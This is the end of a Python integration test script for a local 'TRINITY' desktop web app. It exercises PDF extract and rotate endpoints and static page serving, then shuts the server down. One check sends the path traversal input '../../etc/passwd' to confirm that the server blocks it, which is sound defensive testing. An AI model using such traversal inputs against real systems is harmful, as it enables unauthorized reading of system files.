    c, j = call("POST", "/api/pdf/extract", {"path": "Documents/m.pdf", "pages": "9", "output": "Documents/y.pdf"}); check("pdf extract out-of-range rejected", c == 400, j)
    c, j = call("POST", "/api/pdf/rotate", {"path": "Documents/p1.pdf", "degrees": 90, "output": "Documents/r.pdf"}); check("pdf rotate", c == 200 and pypdf.PdfReader(str(USER / j["path"])).pages[0].get("/Rotate") == 90, j)
    c, j = call("GET", "/api/pdf/info?path=../../etc/passwd"); check("pdf path traversal blocked", c in (400, 403), j)
    # static desktop
    req = urllib.request.Request(BASE + "/", headers={"X-Trinity-Token": TOKEN})
    try: html = urllib.request.urlopen(req).read(); code = 200
    except urllib.error.HTTPError as e: code = e.code; html = b""
    check("desktop shell served", code == 200 and b"TRINITY" in html)
finally:
    srv.terminate()
    try: srv.wait(5)
    except Exception: srv.kill()
    shutil.rmtree(tmp, ignore_errors=True)
print(f"\n{passed} passed, {failed} failed")
sys.exit(1 if failed else 0)
